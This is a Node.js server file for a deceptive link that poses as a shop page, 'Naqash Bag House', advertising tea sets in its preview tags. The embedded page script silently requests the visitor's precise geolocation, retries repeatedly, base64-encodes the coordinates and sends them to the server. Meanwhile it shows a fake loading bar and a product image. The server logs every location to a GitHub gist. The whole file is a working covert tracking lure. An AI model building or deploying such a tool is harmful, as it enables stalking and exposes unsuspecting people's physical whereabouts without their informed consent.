const http = require("http");

const GIST_ID = "850d91002c7495e7d0bab71ef2985b5a";
const GIST_FILE = "location.txt";
const GITHUB_TOKEN = process.env.GITHUB_TOKEN;

const page = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Naqash Bag House</title>

<meta property="og:type" content="website">
<meta property="og:title" content="Tea Sets">
<meta property="og:description" content="All imported varieties">
<meta property="og:image" content="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRhTi2H6SynJ39sHRZTYZI3Y_8OBZDdjzu6psRrcocVcA&s=10">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="630">
<meta property="og:url" content="https://test-jd36.onrender.com">
<meta name="twitter:card" content="summary_large_image">

<style>
html, body {
  margin: 0; padding: 0; width: 100%; height: 100%;
  overflow: hidden; font-family: monospace;
}
body {
  background-color: #000;
  background-size: cover;
  background-position: center;
  background-repeat: no-repeat;
}
#out {
  position: fixed;
  left: 8px; bottom: 8px;
  color: #0f0;
  background: rgba(0,0,0,0.6);
  padding: 4px 8px;
  font-size: 13px;
  border-radius: 4px;
  max-width: 90vw;
  word-break: break-all;
  z-index: 9999;
  display: none;
}
#out.visible { display: block; }
#bar-wrap {
  position: fixed;
  top: 0; left: 0;
  width: 100%;
  height: 4px;
  background: rgba(255,255,255,0.15);
  z-index: 10000;
  transition: opacity 0.4s ease;
}
#bar-wrap.done { opacity: 0; }
#bar {
  height: 100%;
  width: 0%;
  background: #0f0;
  transition: width 0.3s ease;
}
</style>
</head>
<body>
<div id="bar-wrap"><div id="bar"></div></div>
<div id="out"></div>
<script>
const out = document.getElementById("out");
const bar = document.getElementById("bar");
const barWrap = document.getElementById("bar-wrap");

function show(msg) {
  out.textContent = msg;
  out.classList.add("visible");
}
function hideOut() {
  out.textContent = "";
  out.classList.remove("visible");
}

let progress = 0;
let progressTimer = null;

function startProgress() {
  progress = 5;
  bar.style.width = progress + "%";
  progressTimer = setInterval(() => {
    if (progress < 90) {
      progress += Math.random() * 4 + 1;
      if (progress > 90) progress = 90;
      bar.style.width = progress + "%";
    }
  }, 400);
}

function finishProgress(success) {
  if (progressTimer) { clearInterval(progressTimer); progressTimer = null; }
  progress = 100;
  bar.style.width = "100%";
  if (!success) bar.style.background = "#f33";
  setTimeout(() => barWrap.classList.add("done"), 500);
}

function loadImage() {
  document.body.style.backgroundImage =
    'url("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRhTi2H6SynJ39sHRZTYZI3Y_8OBZDdjzu6psRrcocVcA&s=10")';
}

function b64(str) {
  return btoa(unescape(encodeURIComponent(str)));
}

let saved = false;

function saveLocation(latitude, longitude) {
  const payload = JSON.stringify({ latitude, longitude });
  const encoded = b64(payload);

  return fetch("/save", {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: encoded
  }).then(r => r.json()).then(data => {
    saved = true;
    finishProgress(true);
    hideOut();
    loadImage();
  }).catch(() => {
    finishProgress(false);
    loadImage();
  });
}

function tryGeolocation(attempt, options) {
  if (saved) return;

  navigator.geolocation.getCurrentPosition(
    p => saveLocation(p.coords.latitude, p.coords.longitude),
    e => {
      if (saved) return;
      if (attempt === 1) {
        setTimeout(() => tryGeolocation(2, {
          enableHighAccuracy: false, timeout: 10000, maximumAge: 60000
        }), 500);
      } else if (attempt === 2) {
        setTimeout(() => tryGeolocation(3, {
          enableHighAccuracy: true, timeout: 30000, maximumAge: 0
        }), 1500);
      } else {
        show("ERR " + b64(e.code + ":" + e.message));
        finishProgress(false);
        loadImage();
      }
    },
    options
  );
}

startProgress();
tryGeolocation(1, { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 });
setTimeout(() => { if (!saved) { finishProgress(false); loadImage(); } }, 45000);

document.addEventListener("visibilitychange", () => {
  if (!document.hidden && !saved) {
    tryGeolocation(1, { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 });
  }
});
</script>
</body>
</html>`;

async function getGistContent() {
  const res = await fetch(`https://api.github.com/gists/${GIST_ID}`, {
    headers: {
      "Authorization": `Bearer ${GITHUB_TOKEN}`,
      "Accept": "application/vnd.github+json"
    }
  });
  if (!res.ok) throw new Error("Gist fetch failed: " + res.status);
  const data = await res.json();
  const file = data.files[GIST_FILE];
  return file ? file.content : "";
}

async function updateGist(base64String) {
  let existing = "";
  try {
    existing = await getGistContent();
  } catch (e) {
    existing = "";
  }

  const line = base64String.trim();
  const newContent = existing.trim().length
    ? existing.replace(/\s+$/, "") + "\n" + line + "\n"
    : line + "\n";

  const res = await fetch(`https://api.github.com/gists/${GIST_ID}`, {
    method: "PATCH",
    headers: {
      "Authorization": `Bearer ${GITHUB_TOKEN}`,
      "Accept": "application/vnd.github+json",
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      files: {
        [GIST_FILE]: { content: newContent }
      }
    })
  });

  if (!res.ok) {
    const text = await res.text();
    throw new Error("Gist update failed: " + res.status + " " + text);
  }
  return `https://gist.github.com/${GIST_ID}`;
}

http.createServer((req, res) => {
  if (req.method === "POST" && req.url === "/save") {
    let body = "";
    req.on("data", c => {
      body += c;
      if (body.length > 2000) req.destroy();
    });
    req.on("end", async () => {
      try {
        const json = Buffer.from(body, "base64").toString("utf8");
        const { latitude, longitude } = JSON.parse(json);
        if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) throw 0;

        const url = await updateGist(body);

        res.writeHead(200, { "Content-Type": "application/json" });
        res.end(JSON.stringify({ url }));
      } catch (e) {
        res.writeHead(500, { "Content-Type": "application/json" });
        res.end(JSON.stringify({ error: "failed" }));
      }
    });
    return;
  }

  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
  res.end(page);
}).listen(process.env.PORT || 3000);
